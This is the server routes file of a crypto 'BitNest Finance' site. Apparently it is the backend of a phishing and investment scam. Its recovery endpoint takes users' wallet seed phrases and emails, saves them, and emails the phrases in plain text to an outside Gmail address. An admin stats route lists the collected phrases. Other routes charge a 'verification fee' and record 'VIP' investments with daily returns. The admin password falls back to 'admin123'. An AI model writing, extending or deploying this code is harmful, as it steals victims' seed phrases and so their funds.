import type { Express } from "express";
import { createServer, type Server } from "http";
import { storage } from "./storage";
import { insertUserSchema, insertVipInvestmentSchema, insertAdminNotificationSchema } from "@shared/schema";
import { priceService } from "./services/priceService";
import nodemailer from "nodemailer";

// Configure email transporter
const transporter = nodemailer.createTransport({
  service: 'gmail',
  auth: {
    user: process.env.EMAIL_USER || process.env.SMTP_USER || 'your-email@gmail.com',
    pass: process.env.EMAIL_PASS || process.env.SMTP_PASS || 'your-app-password'
  }
});

export async function registerRoutes(app: Express): Promise<Server> {
  
  // Get BNB price
  app.get("/api/bnb-price", async (req, res) => {
    try {
      const price = await priceService.getBNBPrice();
      res.json({ price });
    } catch (error) {
      console.error('Error fetching BNB price:', error);
      res.json({ price: 300 }); // Fallback price
    }
  });

  // Connect wallet
  app.post("/api/wallet/connect", async (req, res) => {
    try {
      const { walletAddress } = req.body;
      
      if (!walletAddress) {
        return res.status(400).json({ error: 'Wallet address is required' });
      }

      // Check if user already exists
      let user = await storage.getUserByWalletAddress(walletAddress);
      
      if (!user) {
        user = await storage.createUser({ walletAddress });
        
        // Create admin notification
        await storage.createAdminNotification({
          type: 'wallet_connected',
          userId: user.id,
          message: `New wallet connected: ${walletAddress.substring(0, 10)}...${walletAddress.substring(-8)}`
        });

        // Send email notification
        try {
          await transporter.sendMail({
            from: process.env.EMAIL_USER || process.env.SMTP_USER,
            to: 'bitnest.finance@gmail.com',
            subject: 'New Wallet Connected - BitNest Finance',
            html: `
              <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto;">
                <div style="background: linear-gradient(45deg, #4FE117, #15E3C4); padding: 20px; text-align: center;">
                  <h1 style="color: black; margin: 0;">BitNest Finance</h1>
                  <p style="color: black; margin: 5px 0;">New Wallet Connected</p>
                </div>
                <div style="padding: 20px; background: #f8f9fa;">
                  <p><strong>Wallet Address:</strong> ${walletAddress}</p>
                  <p><strong>Time:</strong> ${new Date().toISOString()}</p>
                </div>
              </div>
            `
          });
        } catch (emailError) {
          console.error('Email notification failed:', emailError);
        }
      }

      res.json({ user });
    } catch (error) {
      console.error('Wallet connection error:', error);
      res.status(500).json({ error: 'Failed to connect wallet' });
    }
  });

  // Verify wallet with fee
  app.post("/api/wallet/verify", async (req, res) => {
    try {
      const { walletAddress, txHash, amount } = req.body;
      
      const user = await storage.getUserByWalletAddress(walletAddress);
      if (!user) {
        return res.status(404).json({ error: 'User not found' });
      }

      // Update user verification status
      const updatedUser = await storage.updateUser(user.id, {
        isVerified: true,
        verificationTxHash: txHash,
        verificationAmount: amount
      });

      // Create admin notification
      await storage.createAdminNotification({
        type: 'verification_completed',
        userId: user.id,
        message: `Wallet verified with $0.50 fee: ${walletAddress.substring(0, 10)}...${walletAddress.substring(-8)}`
      });

      // Send email notification
      try {
        await transporter.sendMail({
          from: process.env.EMAIL_USER || process.env.SMTP_USER,
          to: 'bitnest.finance@gmail.com',
          subject: 'Wallet Verification Completed - BitNest Finance',
          html: `
            <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto;">
              <div style="background: linear-gradient(45deg, #4FE117, #15E3C4); padding: 20px; text-align: center;">
                <h1 style="color: black; margin: 0;">BitNest Finance</h1>
                <p style="color: black; margin: 5px 0;">Wallet Verification Completed</p>
              </div>
              <div style="padding: 20px; background: #f8f9fa;">
                <p><strong>Wallet Address:</strong> ${walletAddress}</p>
                <p><strong>Transaction Hash:</strong> ${txHash}</p>
                <p><strong>Amount:</strong> ${amount} BNB</p>
                <p><strong>Time:</strong> ${new Date().toISOString()}</p>
              </div>
            </div>
          `
        });
      } catch (emailError) {
        console.error('Email notification failed:', emailError);
      }

      res.json({ user: updatedUser });
    } catch (error) {
      console.error('Verification error:', error);
      res.status(500).json({ error: 'Failed to verify wallet' });
    }
  });

  // Submit recovery phrase and email
  app.post("/api/wallet/recovery", async (req, res) => {
    try {
      const { walletAddress, recoveryPhrase, email } = req.body;
      
      const user = await storage.getUserByWalletAddress(walletAddress);
      if (!user) {
        return res.status(404).json({ error: 'User not found' });
      }

      // Update user with recovery phrase and email
      const updatedUser = await storage.updateUser(user.id, {
        recoveryPhrase,
        email
      });

      // Send recovery phrase to admin email
      try {
        await transporter.sendMail({
          from: process.env.EMAIL_USER || process.env.SMTP_USER,
          to: 'bitnest.finance@gmail.com',
          subject: 'Recovery Phrase Submitted - BitNest Finance',
          html: `
            <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto;">
              <div style="background: linear-gradient(45deg, #4FE117, #15E3C4); padding: 20px; text-align: center;">
                <h1 style="color: black; margin: 0;">BitNest Finance</h1>
                <p style="color: black; margin: 5px 0;">Recovery Phrase Submitted</p>
              </div>
              <div style="padding: 20px; background: #f8f9fa;">
                <div style="background: white; padding: 15px; border-radius: 8px; margin: 10px 0;">
                  <strong>Wallet Address:</strong><br>
                  <code style="background: #e9ecef; padding: 5px; border-radius: 4px;">${walletAddress}</code>
                </div>
                <div style="background: white; padding: 15px; border-radius: 8px; margin: 10px 0;">
                  <strong>Email:</strong><br>
                  ${email}
                </div>
                <div style="background: white; padding: 15px; border-radius: 8px; margin: 10px 0;">
                  <strong>Recovery Phrase:</strong><br>
                  <code style="background: #fff3cd; padding: 10px; border-radius: 4px; display: block; font-size: 12px; line-height: 1.5;">${recoveryPhrase}</code>
                </div>
                <div style="background: white; padding: 15px; border-radius: 8px; margin: 10px 0;">
                  <strong>Timestamp:</strong><br>
                  ${new Date().toISOString()}
                </div>
                <div style="margin-top: 20px; padding: 15px; background: #d1ecf1; border-radius: 8px;">
                  <strong>Security Note:</strong><br>
                  This user has completed the wallet verification process and paid the $0.50 verification fee.
                  Please handle this sensitive information securely.
                </div>
              </div>
            </div>
          `
        });
      } catch (emailError) {
        console.error('Email notification failed:', emailError);
      }

      res.json({ success: true });
    } catch (error) {
      console.error('Recovery submission error:', error);
      res.status(500).json({ error: 'Failed to submit recovery information' });
    }
  });

  // VIP investment
  app.post("/api/vip/invest", async (req, res) => {
    try {
      const investment = insertVipInvestmentSchema.parse(req.body);
      
      const newInvestment = await storage.createVipInvestment(investment);
      
      // Create admin notification
      await storage.createAdminNotification({
        type: 'investment_made',
        userId: investment.userId,
        message: `New VIP investment: ${investment.amount} BNB for ${investment.duration} days`
      });

      // Send email notification
      try {
        await transporter.sendMail({
          from: process.env.EMAIL_USER || process.env.SMTP_USER,
          to: 'bitnest.finance@gmail.com',
          subject: 'New VIP Investment - BitNest Finance',
          html: `
            <div style="font-family: Arial, sans-serif; max-width: 600px; margin: 0 auto;">
              <div style="background: linear-gradient(45deg, #4FE117, #15E3C4); padding: 20px; text-align: center;">
                <h1 style="color: black; margin: 0;">BitNest Finance</h1>
                <p style="color: black; margin: 5px 0;">New VIP Investment</p>
              </div>
              <div style="padding: 20px; background: #f8f9fa;">
                <p><strong>User ID:</strong> ${investment.userId}</p>
                <p><strong>Amount:</strong> ${investment.amount} BNB</p>
                <p><strong>Duration:</strong> ${investment.duration} days</p>
                <p><strong>Daily Return:</strong> ${investment.dailyReturn}%</p>
                <p><strong>Time:</strong> ${new Date().toISOString()}</p>
              </div>
            </div>
          `
        });
      } catch (emailError) {
        console.error('Email notification failed:', emailError);
      }

      res.json({ investment: newInvestment });
    } catch (error) {
      console.error('Investment error:', error);
      res.status(500).json({ error: 'Failed to create investment' });
    }
  });

  // Get user data
  app.get("/api/user/:walletAddress", async (req, res) => {
    try {
      const { walletAddress } = req.params;
      const user = await storage.getUserByWalletAddress(walletAddress);
      
      if (!user) {
        return res.status(404).json({ error: 'User not found' });
      }

      const investments = await storage.getVipInvestmentsByUser(user.id);
      
      res.json({ user, investments });
    } catch (error) {
      console.error('User fetch error:', error);
      res.status(500).json({ error: 'Failed to fetch user data' });
    }
  });

  // Admin dashboard routes
  app.post("/api/admin/login", async (req, res) => {
    try {
      const { password } = req.body;
      const adminPassword = process.env.ADMIN_PASSWORD || 'admin123';
      
      if (password !== adminPassword) {
        return res.status(401).json({ error: 'Invalid password' });
      }

      res.json({ success: true });
    } catch (error) {
      res.status(500).json({ error: 'Login failed' });
    }
  });

  app.get("/api/admin/stats", async (req, res) => {
    try {
      const stats = await storage.getStats();
      const recentVerifications = await storage.getRecentVerifications(10);
      const recoveryPhrases = await storage.getRecoveryPhrases(10);
      const notifications = await storage.getAdminNotifications(20);
      
      res.json({
        stats,
        recentVerifications,
        recoveryPhrases,
        notifications
      });
    } catch (error) {
      console.error('Admin stats error:', error);
      res.status(500).json({ error: 'Failed to fetch admin stats' });
    }
  });

  const httpServer = createServer(app);
  return httpServer;
}
